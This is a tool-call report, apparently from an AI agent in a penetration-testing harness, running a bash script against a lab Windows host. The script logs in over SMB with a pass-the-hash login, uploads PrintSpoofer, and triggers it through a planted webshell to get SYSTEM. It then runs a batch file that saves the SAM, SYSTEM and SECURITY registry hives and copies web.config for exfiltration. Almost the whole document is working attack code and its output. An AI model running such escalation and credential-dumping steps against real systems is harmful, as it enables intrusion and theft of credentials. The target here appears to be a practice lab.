# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-4
- **Identifier**: deploy_printspoofer_run_sys_ev
- **Call ID**: 3G1LM6Ejx0U2fbusX6HijDAYyI5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    set +e
    mkdir -p /tmp/loot/sys_via_webshell
    cd /tmp/loot/sys_via_webshell

    # 1) 上传 PrintSpoofer64 + trigger.bat 到 22 'all' 共享
    python3 - <<'PY'
    import sys, os, hashlib, io, urllib.request, urllib.parse
    sys.path.insert(0, '/home/djx/.local/lib/python3.8/site-packages')

    nt = hashlib.new('md4', 'vagrant'.encode('utf-16-le')).digest()
    from impacket.smbconnection import SMBConnection

    def make_cb(d):
        st = {'o': 0}
        def cb(sz):
            c = d[st['o']:st['o']+sz]; st['o'] += len(c); return c
        return cb

    c = SMBConnection('192.168.56.22','192.168.56.22',sess_port=445,timeout=15)
    c.login('vagrant','',nthash=nt,domain='SEVENKINGDOMS')
    print('SMB login OK', flush=True)

    # PrintSpoofer64.exe 27136B
    with open('/tmp/loot/sys_via_webshell/PrintSpoofer64.exe','rb') as f:
        ps_data = f.read()
    c.putFile('all', 'PrintSpoofer64.exe', make_cb(ps_data))
    print(f'PrintSpoofer64.exe UPLOAD OK ({len(ps_data)}B)', flush=True)

    # trigger.bat - 写到 C:\evidence_22_sys, 由 PrintSpoofer 以 SYSTEM 身份运行
    trigger = b'''@echo off
    mkdir C:\\evidence_22_sys 2>nul
    whoami > C:\\evidence_22_sys\\whoami.txt 2>&1
    hostname >> C:\\evidence_22_sys\\whoami.txt
    echo --- >> C:\\evidence_22_sys\\whoami.txt
    whoami /groups > C:\\evidence_22_sys\\groups.txt 2>&1
    whoami /priv > C:\\evidence_22_sys\\priv.txt 2>&1
    whoami /user > C:\\evidence_22_sys\\user.txt 2>&1
    ipconfig /all > C:\\evidence_22_sys\\ipconfig.txt 2>&1
    net user > C:\\evidence_22_sys\\net_user.txt 2>&1
    net localgroup Administrators > C:\\evidence_22_sys\\local_admins.txt 2>&1
    tasklist /SVC > C:\\evidence_22_sys\\tasklist_svc.txt 2>&1
    reg save HKLM\\SAM C:\\evidence_22_sys\\sam.save /y > C:\\evidence_22_sys\\regsave.log 2>&1
    reg save HKLM\\SYSTEM C:\\evidence_22_sys\\system.save /y >> C:\\evidence_22_sys\\regsave.log 2>&1
    reg save HKLM\\SECURITY C:\\evidence_22_sys\\security.save /y >> C:\\evidence_22_sys\\regsave.log 2>&1
    type C:\\inetpub\\wwwroot\\web.config > C:\\evidence_22_sys\\web.config 2>&1
    copy /Y C:\\inetpub\\wwwroot\\Default.aspx C:\\evidence_22_sys\\Default.aspx > nul 2>&1
    '''
    c.putFile('all', 'trigger_sys.bat', make_cb(trigger))
    print(f'trigger_sys.bat UPLOAD OK ({len(trigger)}B)', flush=True)
    c.logoff()
    PY

    echo '=== Step 2: webshell trigger PrintSpoofer64 ==='
    # 通过 webshell 调用 PrintSpoofer64 -c "cmd /c \\192.168.56.22\all\trigger_sys.bat"
    # PrintSpoofer 会以 SYSTEM 身份拉起 cmd
    python3 - <<'PY'
    import urllib.request, urllib.parse
    url = 'http://192.168.56.22/upload/cmd_smb.aspx'
    def ws(cmd):
        qs = urllib.parse.urlencode({'c': cmd})
        try:
            with urllib.request.urlopen(f'{url}?{qs}', timeout=30) as r:
                return r.read().decode('utf-8','replace')
        except Exception as e:
            return f'ERR: {e}'

    # 关键: PrintSpoofer64 -c "cmd /c \\192.168.56.22\all\trigger_sys.bat"
    # 由于 cmd.exe /c 反斜杠会被 webshell 转义, 我们用单引号/双反斜杠
    # 改: 先 webshell 写一个辅助 .bat, 再 PrintSpoofer 调它
    helper = '''@echo off
    \\192.168.56.22\all\trigger_sys.bat
    '''
    import urllib.parse as up
    # webshell echo 写文件
    helper_b64 = helper.encode('utf-16-le').hex()
    ws(f'cmd /c echo {helper_b64}|certutil -decodehex -f - C:\\Windows\\Temp\\run_sys.bat')
    out1 = ws('type C:\\Windows\\Temp\\run_sys.bat')
    print('helper written:', out1[:200], flush=True)

    # 触发 PrintSpoofer 以 SYSTEM 身份跑 helper bat
    out2 = ws('cmd /c \\\\192.168.56.22\\all\\PrintSpoofer64.exe -c "cmd /c C:\\Windows\\Temp\\run_sys.bat"')
    print('PrintSpoofer trigger:', out2[:1500], flush=True)

    import time
    time.sleep(15)
    PY

    echo '=== Step 3: pull evidence via SMB ==='
    python3 - <<'PY'
    import sys, os, hashlib, io
    sys.path.insert(0, '/home/djx/.local/lib/python3.8/site-packages')
    nt = hashlib.new('md4', 'vagrant'.encode('utf-16-le')).digest()
    from impacket.smbconnection import SMBConnection

    OUT = '/tmp/loot/sys_via_webshell'
    c = SMBConnection('192.168.56.22','192.168.56.22',sess_port=445,timeout=15)
    c.login('vagrant','',nthash=nt,domain='SEVENKINGDOMS')

    for fn in ['whoami.txt','groups.txt','priv.txt','user.txt','ipconfig.txt','net_user.txt','local_admins.txt','tasklist_svc.txt','regsave.log','sam.save','system.save','security.save','web.config','Default.aspx']:
        for share, sub in [('C$','evidence_22_sys'), ('C$','evidence')]:
            try:
                buf = io.BytesIO()
                c.getFile(share, f'{sub}\\{fn}', buf.write)
                data = buf.getvalue()
                if data and len(data) > 0:
                    fp = f'{OUT}/22_{fn}'
                    with open(fp, 'wb') as f:
                        f.write(data)
                    kind = '(hive)' if fn.endswith('.save') else ''
                    print(f'  {share}\\{sub}\\{fn}: {len(data)}B {kind}', flush=True)
                    break
            except Exception as e:
                pass
    c.logoff()
    PY
    echo '--- files ---'
    ls -la /tmp/loot/sys_via_webshell/ 2>&1
shell: ""
timeout: 180
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 180 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_2768087270.sh
[info] Stdout(stream):
SMB login OK
PrintSpoofer64.exe UPLOAD OK (27136B)
trigger_sys.bat UPLOAD OK (982B)
=== Step 2: webshell trigger PrintSpoofer64 ===
helper written: <pre></pre>
PrintSpoofer trigger: <pre>[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
</pre>

[info] Stdout(stream):
=== Step 3: pull evidence via SMB ===
--- files ---
total 36
drwxrwxrwx  2 root root  4096 7月   4 11:00 .
drwxrwxrwx 28 root root  4096 7月   4 11:00 ..
-rw-rw-rw-  1 root root 27136 7月   4 11:00 PrintSpoofer64.exe

[info] Execution completed in 16s
``````````

## STDERR

(empty)
